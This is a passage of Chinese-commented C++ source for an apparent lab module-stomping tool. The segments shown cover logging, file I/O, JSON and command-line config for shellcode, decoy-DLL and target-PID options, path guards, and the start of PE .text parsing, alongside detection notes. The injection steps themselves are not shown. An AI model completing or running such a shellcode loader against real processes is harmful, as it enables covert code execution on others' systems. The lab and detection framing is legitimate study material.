// 字段顺序固定为 ts/level/component=modstomp/event/session_id=""/task_id=""/rc/msg，可选 err 与 bytes；
// 失败分支：级别低于 g_lvl 时丢弃；stderr 写失败不改变程序退出码，fprintf 后立即 fflush 保证重定向实时落盘。
static void log_line(const char* level, const char* ev, int rc, const std::string& msg,
                     const std::string& err = "", long long bytes = -1) {
    if (lvl_rank(level) < lvl_rank(g_lvl)) return;
// FILETIME 起点 1601-01-01，换算 116444736000000000（1601→1970 的 100 ns 间隔）后除以 10000 得 UTC 毫秒。
    FILETIME ft; GetSystemTimeAsFileTime(&ft); // FILETIME 起点 1601-01-01，换算为 UTC 毫秒
    uint64_t ms = (((uint64_t(ft.dwHighDateTime)<<32)|ft.dwLowDateTime) - 116444736000000000ULL) / 10000ULL;
// 用 gmtime_s 转 UTC 日历时间并格式化 RFC 3339 毫秒时间戳（年 +1900、月 +1、毫秒补三位）。
    time_t sec = time_t(ms / 1000ULL); struct tm utc = {}; gmtime_s(&utc, &sec);
    char ts[32]; snprintf(ts, sizeof(ts), "%04d-%02d-%02dT%02d:%02d:%02d.%03uZ",
        utc.tm_year+1900, utc.tm_mon+1, utc.tm_mday, utc.tm_hour, utc.tm_min, utc.tm_sec, unsigned(ms%1000ULL));
// 按固定字段顺序写入公共字段与转义后的 msg；事件名与级别来自调用方字面量，msg/err 必须经 jesc 转义。
    fprintf(stderr, "{\"ts\":\"%s\",\"level\":\"%s\",\"component\":\"modstomp\",\"event\":\"%s\","
                    "\"session_id\":\"\",\"task_id\":\"\",\"rc\":%d,\"msg\":\"%s\"", ts, level, ev, rc, jesc(msg).c_str());
// 可选 err 仅在非空时追加；可选 bytes 仅在 >=0 时追加（-1 表示不带字节数）。
    if (!err.empty()) fprintf(stderr, ",\"err\":\"%s\"", jesc(err).c_str());
    if (bytes >= 0) fprintf(stderr, ",\"bytes\":%lld", bytes);
// 收尾对象并补换行，保证一行一条 JSON；fflush 确保日志与后续事件按序落盘。
    fputs("}\n", stderr); fflush(stderr);
}
// ec：拼接「短码: 详情」并在 e 非零时附加 (Win32=e)。输入短码、原因与可选 Win32 错误码，返回日志 err 文本；不校验短码合法性。
static std::string ec(const char* code, const char* what, DWORD e = 0) {
    char t[48] = {}; if (e) snprintf(t, sizeof(t), " (Win32=%lu)", (unsigned long)e);
    return std::string(code) + ": " + what + t;
}
// wrc：D02 第 5.1 节分类，ERROR_ACCESS_DENIED/ERROR_PRIVILEGE_NOT_HELD 归 4(E_PERM)，其余归 2(E_INTERNAL)。
// D02 第 5.1 节：拒绝访问/权限不足 -> 4(E_PERM)；其他系统错误 -> 2(E_INTERNAL)。
static int wrc(DWORD e) { return (e==ERROR_ACCESS_DENIED || e==ERROR_PRIVILEGE_NOT_HELD) ? 4 : 2; }
// wshort：与 wrc 对应的错误短码选择，供 ec 与 log_fail 使用。
static const char* wshort(DWORD e) { return (e==ERROR_ACCESS_DENIED || e==ERROR_PRIVILEGE_NOT_HELD) ? "E_PERM" : "E_INTERNAL"; }
// log_win：把 Win32 错误码同时映射为 rc 与短码，写一条 ERROR 事件（err 字段带 Win32 数值）。
static void log_win(const char* level, const char* ev, DWORD e, const char* what) {
    int rc = wrc(e); log_line(level, ev, rc, what, ec(wshort(e), what, e));
}
// log_fail：显式指定 rc、短码与事件名的失败日志出口，err 文本由 ec 拼出可选 Win32 数值。
static void log_fail(int rc, const char* code, const char* ev, const std::string& what, DWORD e = 0) {
    log_line("ERROR", ev, rc, what, ec(code, what.c_str(), e));
}

```
条件：条件：见卡头前提；本段另需 `stderr` 可写（重定向时由调用方把日志文件放在仅当前用户可读写的隔离目录，测试后删除）。
检测/噪声：检测/噪声：日志为本程序自产记录，不是系统遥测；不含桩字节与凭据，但 `msg` 含测试路径、哈希前 8 位与退出码，重定向到文件时由调用方 shell 产生文件写入。

### 3. 宽字符文件读写与路径护栏工具

本段提供 `read_all`/`write_all` 宽字符文件读写（限定大小上限、拒绝空文件或短读）与 `full_path`/`under_dir`/`is_sys_dir`/`basename` 路径工具，用于拒绝系统目录中的 `<DECOY_DLL>` 并支持 Phantom DLL 靶场副本写入。输入为宽字符路径与字节向量，输出为完整文件内容、规范化路径或目录命中判定；失败时填入 Win32 错误码由调用方归类。

```cpp
// ModuleStomping.cpp 第 3/14 段：宽字符文件读写与路径护栏工具
// read_all：一次性读取文件全部字节。输入宽字符路径 p、上限 maxb、输出 out 与错误码 err；
// 返回 true 表示读满且长度在 1..maxb；false 时 err 为 GetLastError、ERROR_FILE_INVALID（空/超限/查询失败）或短读标记。
// 宽字符文件与路径工具：CreateFileW 保证非 ASCII 路径不被 ANSI 代码页截断。
static bool read_all(const std::wstring& p, size_t maxb, std::vector<uint8_t>& out, DWORD& err) {
    HANDLE h = CreateFileW(p.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
// CreateFileW 保证非 ASCII 路径不被 ANSI 代码页截断；只读并共享读，失败立即记录 GetLastError。
    if (h == INVALID_HANDLE_VALUE) { err = GetLastError(); return false; }
// GetFileSizeEx 查询 64 位文件大小；查询失败返回原 Win32 错误码并关闭句柄。
    LARGE_INTEGER sz = {};
    if (!GetFileSizeEx(h, &sz)) { err = GetLastError(); CloseHandle(h); return false; }
// 拒绝空文件与超过 maxb 的文件（桩 ≤16 MiB、DLL ≤64 MiB、配置 ≤1 MiB），统一归 ERROR_FILE_INVALID。
    if (sz.QuadPart <= 0 || uint64_t(sz.QuadPart) > maxb) { err = ERROR_FILE_INVALID; CloseHandle(h); return false; }
// 按文件大小分配缓冲并单次 ReadFile；大小已受限，DWORD 长度转换安全。
    out.resize(size_t(sz.QuadPart)); DWORD got = 0;
    BOOL ok = ReadFile(h, out.data(), DWORD(out.size()), &got, nullptr); err = ok ? 0 : GetLastError();
// 先关闭句柄，再核对返回值与实际读取字节数；失败或短读清空 out 避免半截内容被后续解析。
    CloseHandle(h);
    if (!ok || got != out.size()) { out.clear(); if (ok) err = ERROR_FILE_INVALID; return false; }
    return true;
}
// write_all：以 CREATE_ALWAYS 覆盖写入整块字节，供 Phantom DLL 改写靶场副本；
// 输入路径 p、数据 d 与输出 err；返回 true 表示写满，失败或短写返回 false 并置 err（短写合成 ERROR_FILE_INVALID）。
static bool write_all(const std::wstring& p, const std::vector<uint8_t>& d, DWORD& err) {
    HANDLE h = CreateFileW(p.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
// 独占写打开并截断目标文件；句柄无效时返回 GetLastError。
    if (h == INVALID_HANDLE_VALUE) { err = GetLastError(); return false; }
// 单次 WriteFile 后关闭句柄，再核对 wrote==d.size()；不重试部分写，失败由调用方按 E_PERM/E_INTERNAL 退出。
    DWORD wrote = 0; BOOL ok = WriteFile(h, d.data(), DWORD(d.size()), &wrote, nullptr); err = ok ? 0 : GetLastError();
    CloseHandle(h);
    if (!ok || wrote != d.size()) { if (ok) err = ERROR_FILE_INVALID; return false; }
    return true;
}
// full_path：调用 GetFullPathNameW 把相对路径规范化为绝对路径，供目录边界比较与远程 LoadLibraryW/PEB 匹配；
// 两次调用分别探测长度与取结果，任一步失败则原样返回输入路径。
static std::wstring full_path(const std::wstring& p) {
    DWORD n = GetFullPathNameW(p.c_str(), 0, nullptr, nullptr); if (!n) return p;
    std::wstring o(n, L'\0'); DWORD got = GetFullPathNameW(p.c_str(), n, &o[0], nullptr);
    if (!got || got >= n) return p; o.resize(got); return o;
}
// under_dir：判断 p 是否严格位于目录 d 之下（不含等于 d 本身），不区分大小写，
// 要求前缀后紧跟反斜杠或斜杠，避免 C:\Windows 与 C:\Windows2 这类同前缀误判。
static bool under_dir(const std::wstring& p, const std::wstring& d) {
    std::wstring a = full_path(p), b = full_path(d);
    return a.size() > b.size() && _wcsnicmp(a.c_str(), b.c_str(), b.size()) == 0 && (a[b.size()] == L'\\' || a[b.size()] == L'/');
}
// is_sys_dir：拒绝 System32 与 SysWOW64 中的系统 DLL，返回 true 表示命中受保护目录；
// GetSystemDirectoryW 取系统目录，失败或截断时返回 false 交由其余护栏兜底。
static bool is_sys_dir(const std::wstring& p) { // 拒绝 System32 与 SysWOW64 中的系统 DLL
    wchar_t sd[MAX_PATH+1] = {}; UINT n = GetSystemDirectoryW(sd, MAX_PATH+1); if (!n || n > MAX_PATH) return false;
    return under_dir(p, std::wstring(sd, n)) || under_dir(p, full_path(std::wstring(sd, n) + L"\\..") + L"\\SysWOW64");
}
// basename：取路径最后一个反斜杠或斜杠之后的文件名，供 Phantom 分支拼接靶场副本路径；无分隔符时原样返回。
static std::wstring basename(const std::wstring& p) {
    const wchar_t* s = p.c_str(), *a = wcsrchr(s, L'\\'), *b = wcsrchr(s, L'/');
    const wchar_t* k = (a && b) ? (a > b ? a : b) : (a ? a : b);
    return k ? std::wstring(k + 1) : p;
}

```
条件：条件：见卡头前提；本段另需进程对自备测试文件与 Phantom 靶场副本目录具有相应读写权限；路径已由 resolve 校验为非空且 ≤260 字符。
检测/噪声：检测/噪声：打开与读写自备 DLL/桩文件属于本机文件访问，可被文件审计或 EDR 文件遥测记录；路径规范化与目录名查询不产生独立可观测行为。

### 4. 最小扁平 JSON 对象解析器

本段定义 `JV`（四个已知字段与未知字段计数）、`JS` 状态和 `parse_json`，仅用标准库解析 ≤1 MiB 的 UTF-8 无 BOM 扁平 JSON 对象。输入为配置文本，输出为 `JV`；拒绝空文件、超长、BOM、非法 UTF-8、语法错误、重复键与尾随内容（返回 `JS::Syntax` → `E_JSON`），已知字段类型不符返回 `JS::Type` → `E_VERIFY`，未知字段忽略并计数告警。

```cpp
// ModuleStomping.cpp 第 4/14 段：最小扁平 JSON 对象解析器
// JV：解析结果。sc/dll/lvl/pid 存四个 D02/卡内字段值，h* 标记字段是否出现，unknown 统计忽略的未知键数。
// JS：解析状态，Ok 成功、Syntax 语法/编码错误（E_JSON）、Type 已知字段类型不符（E_VERIFY）。
// 最小扁平 JSON 对象解析器：拒绝 BOM、非 UTF-8、重复键、顶层非对象、超 1 MiB（E_JSON=3）；
// 已知字段类型不符返回 E_VERIFY(3)，未知字段忽略并计数告警。
struct JV { std::string sc, dll, lvl, pid; bool hsc=false, hdll=false, hlvl=false, hpid=false; int unknown=0; };
enum class JS { Ok, Syntax, Type };
// parse_json：单遍扁平对象解析。输入配置文本 t 与输出 o；返回 JS 状态，不抛异常。
// 先拒绝空文件、超过 MAX_CFG 与 UTF-8 BOM（EF BB BF），再以 u8u16(MB_ERR_INVALID_CHARS) 校验 UTF-8 合法性。
static JS parse_json(const std::string& t, JV& o) {
    if (t.empty() || t.size() > MAX_CFG || (t.size()>=3 && (uint8_t)t[0]==0xEF && (uint8_t)t[1]==0xBB && (uint8_t)t[2]==0xBF)) return JS::Syntax;
    if (!t.empty() && u8u16(t).empty()) return JS::Syntax; // 非 UTF-8（MB_ERR_INVALID_CHARS）
// ws lambda：跳过 JSON 允许的四种空白；str lambda：解析带引号字符串并解码转义序列，返回是否合法闭合。
    size_t i = 0;
    auto ws = [&](){ while(i<t.size() && (t[i]==' '||t[i]=='\t'||t[i]=='\n'||t[i]=='\r')) ++i; };
    auto str = [&](std::string& s)->bool {
// str 要求起始双引号，逐字节扫描；未转义控制字符 (<0x20) 直接判非法，普通字节原样写入。
        if (i>=t.size() || t[i]!='"') return false; ++i; s.clear();
        while (i<t.size() && t[i]!='"') {
            unsigned char c = (unsigned char)t[i++]; if (c < 0x20) return false;
            if (c != '\\') { s.push_back(char(c)); continue; }
// 反斜杠后读取转义类型：\" \\ \/ 与 \b \f \n \r \t 还原为对应字符，其余未知转义返回 false。
            if (i>=t.size()) return false; char e = t[i++];
            switch(e){ case '"': case '\\': case '/': s.push_back(e); break;
                case 'b': s.push_back('\b'); break; case 'f': s.push_back('\f'); break;
                case 'n': s.push_back('\n'); break; case 'r': s.push_back('\r'); break;
                case 't': s.push_back('\t'); break;
// \u 转义读取 4 位十六进制码元，按 1/2/3 字节 UTF-8 模板编码回写；孤立代理项按码点直接编码（后续 UTF-8 校验不覆盖，配置字段为 ASCII 路径）。
                case 'u': { if (i+4>t.size()) return false; uint32_t cp=0;
                    for(int k=0;k<4;++k){ char h=t[i++]; cp<<=4;
                        if(h>='0'&&h<='9') cp|=uint32_t(h-'0'); else if(h>='a'&&h<='f') cp|=uint32_t(h-'a'+10);
                        else if(h>='A'&&h<='F') cp|=uint32_t(h-'A'+10); else return false; }
                    if(cp<0x80) s.push_back(char(cp)); else if(cp<0x800){ s.push_back(char(0xC0|(cp>>6))); s.push_back(char(0x80|(cp&0x3F))); }
                    else { s.push_back(char(0xE0|(cp>>12))); s.push_back(char(0x80|((cp>>6)&0x3F))); s.push_back(char(0x80|(cp&0x3F))); }
                    break; }
                default: return false; }
        }
// 闭合引号才算成功；文本耗尽仍无闭合引号返回 false。
        if (i>=t.size() || t[i]!='"') return false; ++i; return true;
    };
// 顶层必须是对象 '{'，空对象 {} 且无尾随内容直接返回 Ok。
    ws(); if (i>=t.size() || t[i]!='{') return JS::Syntax; ++i;
    std::vector<std::string> seen; ws();
    if (i<t.size() && t[i]=='}') { ++i; ws(); return i==t.size()?JS::Ok:JS::Syntax; }
// 逐个读取 key 并用 seen 向量查重，重复键按 E_JSON 拒绝；键后必须是冒号。
    for (;;) {
        ws(); std::string k, v; if (!str(k)) return JS::Syntax;
        if (std::find(seen.begin(), seen.end(), k) != seen.end()) return JS::Syntax; seen.push_back(k);
        ws(); if (i>=t.size() || t[i]!=':') return JS::Syntax; ++i; ws(); if (i>=t.size()) return JS::Syntax;
// 字符串值由 str 解码；非字符串值按字面量扫描到空白/逗号/右花括号，仅允许 true/false/null 或数字字符集。
        bool is_str = (t[i]=='"');
        if (is_str) { if (!str(v)) return JS::Syntax; }
        else { size_t s=i; while(i<t.size() && t[i]!=',' && t[i]!='}' && t[i]!=' ' && t[i]!='\t' && t[i]!='\n' && t[i]!='\r') ++i;
            v=t.substr(s,i-s); if(v.empty()) return JS::Syntax;
            bool okv = (v=="true"||v=="false"||v=="null");
            if(!okv){ okv=true; for(char c:v) if(!((c>='0'&&c<='9')||c=='-'||c=='+'||c=='.'||c=='e'||c=='E')) okv=false; }
            if(!okv) return JS::Syntax; }
// 已知字段白名单为 shellcode_file/decoy_dll/log_level/target_pid，其余计入 unknown 由 resolve 记一次 WARN。
        bool known = (k=="shellcode_file"||k=="decoy_dll"||k=="log_level"||k=="target_pid");
        if (known) {
// target_pid 仅接受十进制整数（负数与小数留给 u32dec 报 E_VERIFY）；其余三个已知字段必须是 JSON 字符串。
            if (k=="target_pid") { // 仅接受十进制整数（负数/小数留给十进制解析阶段报 E_VERIFY）
                if(is_str || v.find_first_of(".eE+")!=std::string::npos || v=="-") return JS::Type;
                o.pid=v; o.hpid=true;
            } else {
                if(!is_str) return JS::Type;
                if(k=="shellcode_file"){o.sc=v;o.hsc=true;} else if(k=="decoy_dll"){o.dll=v;o.hdll=true;} else {o.lvl=v;o.hlvl=true;}
            }
// 字段结束后只接受逗号继续或右花括号结束，其他字符、文本提前结束或对象后有尾随内容均归 Syntax。
        } else ++o.unknown;
        ws(); if (i>=t.size()) return JS::Syntax;
        if (t[i]==',') { ++i; continue; }
        if (t[i]=='}') { ++i; break; }
        return JS::Syntax;
    }
    ws(); return i==t.size()?JS::Ok:JS::Syntax;
}

```
条件：条件：见卡头前提；本段另需输入文本已由 `read_all` 限制在 1 MiB 内；配置仅接受顶层对象，`target_pid` 为十进制整数，其余三个已知字段为字符串。
检测/噪声：检测/噪声：无独立行为，随主流程（配置合并与 resolve）触发；纯内存解析不产生文件、进程或网络事件。

### 5. 配置结构体、十进制解析与命令行参数解析

本段定义合并后选项 `Opt` 与命令行原始值 `Cli`，实现 `u32dec`（严格十进制 uint32）、`envw`（宽字符环境变量读取）与 `parse_cli`。输入 `argc`/`argv`，输出 `Cli`；未知参数、缺值或 `--wait-ms` 非 100..600000 的十进制数时写 `fatal` 日志并返回 1（`E_ARG`），成功返回 0。

```cpp
// ModuleStomping.cpp 第 5/14 段：配置结构体、十进制解析与命令行参数解析
// Opt：四层合并后的运行选项。sc/dll/lab 为宽字符路径；mode/trig/lvl/exp 为本卡自有选项；
// pid=0 表示本进程演示，xproc 标记跨进程，wait=5000 为默认等待毫秒，ack 为 --lab-ack 确认标记，self/help 对应开关。
// 配置与命令行合并：命令行 > 环境变量 > JSON > 编译宏；来源用于区分 CLI(1) 与其他(3) 数字错误。
struct Opt { std::wstring sc, dll, lab; std::string lvl="INFO", mode="stomp", trig="thread", exp;
    uint32_t pid=0, wait=5000; bool xproc=false, keep=false, ack=false, self=false, help=false; };
// Cli：命令行原始值。h* 标记各选项是否显式出现，用于区分 CLI(优先级最高) 与环境变量/JSON/编译宏；keep/ack/self/help 为布尔开关。
struct Cli { std::wstring cfg, sc, dll, lab, pid; std::string lvl, mode, trig, exp;
    bool hcfg=false, hsc=false, hdll=false, hlab=false, hpid=false, hlvl=false, hmode=false, htrig=false, hexp=false, hwait=false;
    bool keep=false, ack=false, self=false, help=false; uint32_t wait=5000; };
// u32dec：严格解析 1..10 位纯十进制 uint32。输入 s 与输出 v；成功返回 true，空串/超长/非数字/>0xFFFFFFFF 返回 false。
// 逐位累加并用 uint64_t 中间值做溢出检查，避免 strtoul 接受符号、空白或溢出回绕。
static bool u32dec(const std::string& s, uint32_t& v) {
    if(s.empty()||s.size()>10) return false; uint64_t a=0;
    for(char c:s){ if(c<'0'||c>'9') return false; a=a*10+uint64_t(c-'0'); if(a>0xFFFFFFFFULL) return false; }
    v=uint32_t(a); return true;
}
// envw：读取宽字符环境变量。输入变量名 n 与输出 v；未设置或空串（c<=1）返回 false，读取成功且未截断返回 true。
// 先以 nullptr 探测所需字符数 c（含结尾 NUL），再分配 c-1 长度并二次读取，避免定长缓冲截断非 ASCII 路径。
static bool envw(const wchar_t* n, std::wstring& v) {
    DWORD c = GetEnvironmentVariableW(n, nullptr, 0); if (c <= 1) return false; // 未设置/空串视为缺项
    v.resize(c-1); DWORD got = GetEnvironmentVariableW(n, &v[0], c); if (!got || got >= c) return false;
    v.resize(got); return true;
}
// parse_cli：扫描命令行写入 Cli。输入 argc/argv 与输出 c；返回 0 成功，1 表示参数错误并已写 fatal 日志。
static int parse_cli(int argc, wchar_t** argv, Cli& c) {
    for (int i=1; i<argc; ++i) {
// 把宽字符参数转 UTF-8 便于与 ASCII 选项名比较；值参数仍保留宽字符形式供文件路径使用。
        std::string a = u16u8(argv[i]);
// val lambda：取当前选项的下一个参数到 dst；缺值时写 E_ARG(1) fatal 并返回 false，成功时前移下标 i 跳过已消费值。
        auto val = [&](std::wstring& dst)->bool { // 取下一个宽字符参数，缺值按 E_ARG(1) 退出
            if (i+1>=argc) { log_line("ERROR","fatal",1,"missing value for "+a,"E_ARG"); return false; }
            dst = argv[++i]; return true; };
// 路径类选项与 --pid 直接收宽字符值；--log-level/--mode/--trigger/--export/--wait-ms 转 UTF-8 后存字符串。
        std::wstring w;
        if(a=="--config"){ if(!val(c.cfg)) return 1; c.hcfg=true; }
        else if(a=="--shellcode"){ if(!val(c.sc)) return 1; c.hsc=true; }
        else if(a=="--decoy"){ if(!val(c.dll)) return 1; c.hdll=true; }
        else if(a=="--lab-dir"){ if(!val(c.lab)) return 1; c.hlab=true; }
        else if(a=="--pid"){ if(!val(c.pid)) return 1; c.hpid=true; }
// --wait-ms 必须可解析为 uint32 且落在 100..600000 毫秒，否则写 fatal 并返回 1。
        else if(a=="--log-level"||a=="--mode"||a=="--trigger"||a=="--export"||a=="--wait-ms"){
            if(!val(w)) return 1; std::string s = u16u8(w);
            if(a=="--log-level"){c.lvl=s;c.hlvl=true;} else if(a=="--mode"){c.mode=s;c.hmode=true;}
            else if(a=="--trigger"){c.trig=s;c.htrig=true;} else if(a=="--export"){c.exp=s;c.hexp=true;}
            else { if(!u32dec(s,c.wait)||c.wait<100||c.wait>600000){ log_line("ERROR","fatal",1,"invalid --wait-ms","E_ARG"); return 1; } c.hwait=true; }
        }
// 开关类选项仅置位，不消费额外参数；未知参数一律写 fatal(E_ARG) 并返回 1。
        else if(a=="--keep-decoy") c.keep=true; else if(a=="--lab-ack") c.ack=true;
        else if(a=="--selftest") c.self=true; else if(a=="--help") c.help=true;
        else { log_line("ERROR","fatal",1,"unknown argument: "+a,"E_ARG"); return 1; }
    }
    return 0;
}
```
条件：条件：见卡头前提；本段另需宽字符命令行参数；`--pid` 与 `--wait-ms` 仅接受纯十进制数字，其他自检/模式/触发开关只从命令行读取。
检测/噪声：检测/噪声：工具进程启动会产生 Sysmon 1/4688 记录，命令行含 `--mode`/`--decoy`/`--lab-ack` 等参数；非法参数分支只写 `stderr` 日志，不加载 DLL、不打开进程。

### 6. 四层配置合并与适用范围校验（resolve）

`resolve` 按「命令行 > `CSKF_*` 环境变量 > JSON 字段 > 编译期默认宏」合并占位符，读取并解析可选 JSON，更新全局 `g_lvl`，并统一校验路径长度、日志级别、目标 PID、模式组合与 `--lab-ack`。输入 `Cli`，输出 `Opt`；返回 0 成功，1 为 `E_ARG`（CLI 错误、路径非法、未授权等），3 为 `E_JSON`/`E_VERIFY`（JSON 错误、非 CLI 来源的 `target_pid` 非法），4 为配置读取权限错误。

```cpp
// ModuleStomping.cpp 第 6/14 段：四层配置合并与适用范围校验（resolve）
// resolve：四层配置合并与校验。输入命令行原始值 c 与输出 o；返回 0 成功，1/3/4 为对应配置失败并已写 fatal 日志。
// 本卡自有选项（mode/trig/keep/ack/self/help/wait/exp）只来自命令行，先写入 Opt 并校验 mode 与 trigger 取值。
static int resolve(const Cli& c, Opt& o) {
    o.mode=c.hmode?c.mode:"stomp"; o.trig=c.htrig?c.trig:"thread"; o.keep=c.keep; o.ack=c.ack;
    o.self=c.self; o.help=c.help; o.wait=c.hwait?c.wait:5000; o.exp=c.hexp?c.exp:"";
    if((o.mode!="stomp" && o.mode!="phantom") || (o.trig!="thread" && o.trig!="export")) {
        log_line("ERROR","fatal",1,"invalid --mode or --trigger","E_ARG"); return 1; }
// 配置入口优先级：--config > CSKF_CONFIG > 编译宏默认 ./cskf.json；显式来源要求路径可读，默认路径缺失则跳过 JSON 层。
    // 配置入口：--config > CSKF_CONFIG > 默认 ./cskf.json；显式指定但不存在退出 1（E_ARG）。
    std::wstring cfg; bool explicit_cfg=false;
    if(c.hcfg){cfg=c.cfg;explicit_cfg=true;} else if(envw(L"CSKF_CONFIG",cfg)) explicit_cfg=true;
    else cfg=u8u16(CSKF_CONFIG_DEFAULT);
    if(cfg.size()>MAX_PATH_LEN){ log_line("ERROR","fatal",1,"config path too long","E_ARG"); return 1; }
// 读取配置文件并解析：语法错误归 E_JSON(3)，已知字段类型不符归 E_VERIFY(3)，未知键计数 WARN。
    JV js; std::vector<uint8_t> cb; DWORD ce=0;
    if (read_all(cfg, MAX_CFG, cb, ce)) {
        JS st = parse_json(std::string(reinterpret_cast<char*>(cb.data()), cb.size()), js);
        if(st==JS::Syntax){ log_line("ERROR","fatal",3,"invalid JSON config","E_JSON"); return 3; }
        if(st==JS::Type){ log_line("ERROR","fatal",3,"JSON field type mismatch","E_VERIFY"); return 3; }
        if(js.unknown) log_line("WARN","config.unknown",0,"ignored unknown JSON keys: "+std::to_string(js.unknown));
// 读取失败时：显式路径一律报错；默认路径仅在非「文件/路径不存在」时报错（权限问题归 4/E_PERM，其余归 1/E_ARG）。
    } else if (explicit_cfg || (ce!=ERROR_FILE_NOT_FOUND && ce!=ERROR_PATH_NOT_FOUND)) {
        int rc = (wrc(ce)==4) ? 4 : 1;
        log_fail(rc, rc==4?"E_PERM":"E_ARG", "config.load", "config read failed", ce); return rc;
    }
// pick lambda：按 CLI > 环境变量 > JSON > 编译宏依次选取路径值；选择结果始终为宽字符路径。
    std::wstring ev;
    auto pick = [&](bool hc,const std::wstring& cv,const wchar_t* en,bool hj,const std::string& jv,const char* def)->std::wstring{
        if(hc) return cv; if(envw(en,ev)) return ev; if(hj) return u8u16(jv); return u8u16(def); };
// 合并桩路径、诱饵 DLL 路径与日志级别；合并完成后立即用 g_lvl 缓存级别名，供后续 log_line 过滤。
    o.sc  = pick(c.hsc,c.sc,L"CSKF_SHELLCODE_FILE",js.hsc,js.sc,CSKF_SHELLCODE_FILE_DEFAULT);
    o.dll = pick(c.hdll,c.dll,L"CSKF_DECOY_DLL",js.hdll,js.dll,CSKF_DECOY_DLL_DEFAULT);
    o.lvl = c.hlvl ? c.lvl : (envw(L"CSKF_LOG_LEVEL",ev) ? u16u8(ev) : (js.hlvl ? js.lvl : CSKF_LOG_LEVEL_DEFAULT));
    g_lvl = o.lvl.c_str();
// lab 目录仅来自命令行 --lab-dir，默认 ./phantom；pid 来源记录 origin（0=编译宏默认、1=CLI、2=env、3=JSON）。
    o.lab = c.hlab ? c.lab : u8u16("./phantom");
    std::string ps; int origin=0; // 0=仅编译宏默认, 1=CLI, 2=env, 3=JSON
    if(c.hpid){ps=u16u8(c.pid);origin=1;} else if(envw(L"CSKF_TARGET_PID",ev)){ps=u16u8(ev);origin=2;}
    else if(js.hpid){ps=js.pid;origin=3;} else { char b[32]; snprintf(b,sizeof(b),"%d",(int)CSKF_TARGET_PID_DEFAULT); ps=b; }
// 非十进制 target_pid 按来源区分退出码：CLI 归 1(E_ARG)，环境变量/JSON/编译宏归 3(E_VERIFY)；origin!=0 即启用跨进程模式。
    if(!u32dec(ps,o.pid)){ int rc=origin==1?1:3; log_line("ERROR","fatal",rc,"invalid target_pid",origin==1?"E_ARG":"E_VERIFY"); return rc; }
    o.xproc = (origin!=0);
// 路径非空且 ≤260 字符；日志级别必须是 DEBUG/INFO/WARN/ERROR。
    if(o.sc.empty()||o.dll.empty()||o.lab.empty()||o.sc.size()>MAX_PATH_LEN||o.dll.size()>MAX_PATH_LEN||o.lab.size()>MAX_PATH_LEN){
        log_line("ERROR","fatal",1,"invalid path length","E_ARG"); return 1; }
    if(o.lvl!="DEBUG"&&o.lvl!="INFO"&&o.lvl!="WARN"&&o.lvl!="ERROR"){ log_line("ERROR","fatal",1,"invalid log_level","E_ARG"); return 1; }
// 跨进程拒绝 PID 0、4(System) 与当前进程 PID；Phantom 模式仅允许本进程；--trigger export 必须提供 --export。
    if(o.xproc && (o.pid==0 || o.pid==4 || o.pid==GetCurrentProcessId())){ log_line("ERROR","fatal",1,"target PID rejected","E_ARG"); return 1; }
    if(o.mode=="phantom" && o.xproc){ log_line("ERROR","fatal",1,"phantom mode is local-only","E_ARG"); return 1; }
    if(o.trig=="export" && o.exp.empty()){ log_line("ERROR","fatal",1,"--export required","E_ARG"); return 1; }
// 拒绝系统目录下的诱饵 DLL；执行动作前必须显式 --lab-ack（--selftest 与 --help 除外）。
    if(is_sys_dir(o.dll)){ log_line("ERROR","fatal",1,"decoy DLL in system directory rejected","E_ARG"); return 1; }
    if(!o.self && !o.help && !o.ack){ log_line("ERROR","fatal",1,"--lab-ack required","E_ARG"); return 1; }
// 把诱饵 DLL 规范化为绝对路径，使远程 LoadLibraryW 与 PEB Ldr 中 FullDllName 比较口径一致。
    o.dll = full_path(o.dll); // 远程 LoadLibraryW 与 PEB FullDllName 比对统一使用绝对路径
    return 0;
}

```
条件：条件：见卡头前提；本段另需显式 `--config`/`CSKF_CONFIG` 指定路径存在可读；跨进程必须显式提供 0/4/当前 PID 之外的 `<TARGET_PID>`；`--mode phantom` 仅本进程；执行动作前必须传 `--lab-ack`（`--selftest`/`--help` 除外）。
检测/噪声：检测/噪声：读取配置与环境变量属于本机操作，不产生目标侧改动；未知 JSON 键只记一次 `config.unknown` 计数 WARN，不打印字段名与值；`o.dll` 在此规范化为绝对路径供远程加载与 PEB 匹配。

### 7. PE32+ 头解析与 .text 节可用范围定位

本段定义 `PE` 元数据与 `align_up`，实现 `parse_pe`：校验 DOS/NT 签名、AMD64 PE32+、节数范围与节表完整性，并定位指定节（`.text`）的 RVA、虚拟/原始大小与文件偏移。输入为文件字节缓冲与文件大小，输出 `PE`；按 `min(SizeOfRawData, align_up(VirtualSize, SectionAlignment))` 计算可安全改写长度，并校验节跨度不越 `SizeOfImage`、原始数据不越文件末尾；任何不符返回 `false` 与中文原因，由调用方归 `E_VERIFY`(3)。

```cpp
// ModuleStomping.cpp 第 7/14 段：PE32+ 头解析与 .text 节可用范围定位
// PE：只读 PE 元数据。img=SizeOfImage、align=SectionAlignment、rva/vsz/rsz/rptr 为目标节四个核心字段，
// usable=可安全写入长度，exp_rva/exp_sz 为导出目录 RVA 与大小（跨进程导出解析用）。
// PE 解析：校验 DOS/PE32+ AMD64 头，定位 .text；usable=min(SizeOfRawData, align_up(VirtualSize,SectionAlignment))。
// 同时检查 VirtualAddress+节长度<=SizeOfImage、PointerToRawData+SizeOfRawData<=文件大小（file_size>0）。
struct PE { uint32_t img=0, align=0x1000, rva=0, vsz=0, rsz=0, rptr=0, usable=0, exp_rva=0, exp_sz=0; };
// align_up：把 v 向上对齐到 a 的整数倍（用 uint64_t 中间值防溢出）；a=0 时原样返回。
static uint32_t align_up(uint32_t v, uint32_t a) { return a ? uint32_t((uint64_t(v)+a-1)/a*a) : v; }
// parse_pe：解析磁盘 PE 字节并定位指定节。输入 b、文件大小 fsz、节名 sec 与输出 o、why；
// 返回 true 表示结构与范围全部通过；false 时 why 写原因，由调用方按 E_VERIFY(3) 处理。
static bool parse_pe(const std::vector<uint8_t>& b, uint64_t fsz, const char* sec, PE& o, std::string& why) {
// 先检查 DOS 头完整性并检查 e_magic==MZ（0x5A4D），避免直接解引用未对齐或越界内存。
    if(b.size()<sizeof(IMAGE_DOS_HEADER)) { why="DOS header truncated"; return false; }
    const auto* dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(b.data());
